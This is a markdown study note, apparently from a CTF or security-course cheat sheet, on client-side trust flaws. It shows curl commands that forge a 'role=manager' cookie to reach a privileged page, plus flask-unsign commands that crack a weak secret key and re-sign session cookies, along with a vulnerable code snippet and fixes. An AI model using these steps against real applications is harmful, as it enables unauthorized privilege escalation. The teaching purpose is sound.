# Client-side trust: cookies, hidden fields, JS checks (CWE-602, CWE-565)

**Signs**: after login you get a readable cookie (`role=employee`, `admin=false`, `user=bob`,
`level=1`), or a form has `<input type="hidden" name="role" value="user">`, or the UI hides a
button with JS. Hint "your browser alone decides", "edit the lock's note".

## Exploit
```bash
# 1. log in normally, list cookies
curl -si -c jar -d 'username=employee&password=employee123' $T/login | grep -i set-cookie
# 2. the privileged page refuses you
curl -s -b jar $T/manager -o /dev/null -w '%{http_code}\n'      # 403
# 3. flip the value (keep the real session cookie!)
curl -s -b "session=$(grep session jar | awk '{print $7}'); role=manager" $T/manager | grep -o 'flag{[^}]*}'
```
Browser: DevTools → Application → Cookies → edit → reload.

Values to try: `admin`, `manager`, `administrator`, `root`, `staff`, `true`, `1`, `0` (inverted
logic), other user ids/names. Encoded values: base64-decode, edit, re-encode
(`echo -n 'role=admin' | base64`). Hidden fields / JSON bodies: change them in Burp Repeater.

## Signed framework cookies
Not editable without the key — but often **readable**:
- Flask `session=eyJ...` (no dots-only): `flask-unsign --decode --cookie '<value>'`.
  Weak `SECRET_KEY`? `flask-unsign --unsign --cookie '<v>' --wordlist wordlists/secrets/flask-secret-keys.txt`
  then `flask-unsign --sign --cookie "{'role':'admin'}" --secret '<key>'`.
- A leading `.` (`.eJy…`) = the Flask payload is **zlib-compressed**: base64url-decode, then
  inflate (CyberChef "From Base64" URL-safe → "Zlib Inflate"); `flask-unsign --decode` does both.
  Without the inflate step you only see binary garbage.
- **Read it before you think about forging it**: apps put secrets in there. Midterm mt7 kept the
  2FA code in the cookie (`{"pending_code":"8326",…}`), so the second factor was readable by the
  user it was testing ([mt7](../challenges/midterm-2026/mt7-treasury/README.md)). Signed stops
  tampering, not reading (CWE-312/922).
- Express `s%3A<value>.<sig>` (cookie-signature), Rails `_session` (encrypted), Django signed cookies.
- JWT → [jwt](jwt.md).

## Other client-controlled decisions
- Price/quantity/user_id in POST bodies, `isAdmin` in JSON → [mass-assignment](../04-access-control/mass-assignment.md)
- Multi-step flows: request step 3 directly, skipping step 2 (MFA, payment).

Seen in: `auth4` (ExpenseFlow: `role=employee` → `role=manager` on `/manager`).

## Why it happens
The server stores an **authorization decision on the client** (cookie `role=employee`, hidden field
`price=10`, a JS check) and later trusts whatever comes back. The client is fully controlled by the
user: any cookie, field or header can be edited.
```python
resp.set_cookie("role", user.role)                   # at login
if request.cookies.get("role") == "manager": …       # on /manager — the user can just send role=manager
```

## Fix
- Keep identity/role **server-side** (session store, DB) keyed by a random session id; or sign the
  data (signed cookie / JWT with a strong secret) and verify it on every request.
- Recompute prices/permissions on the server; JS checks are UX only.

**Explain it (exam)**: "Client-side enforcement of server-side security (CWE-602) / reliance on
cookies without validation (CWE-565): the role is read from an unsigned cookie, so changing
`role=employee` to `role=manager` grants access. Fix: store the role server-side and check it on each
request."
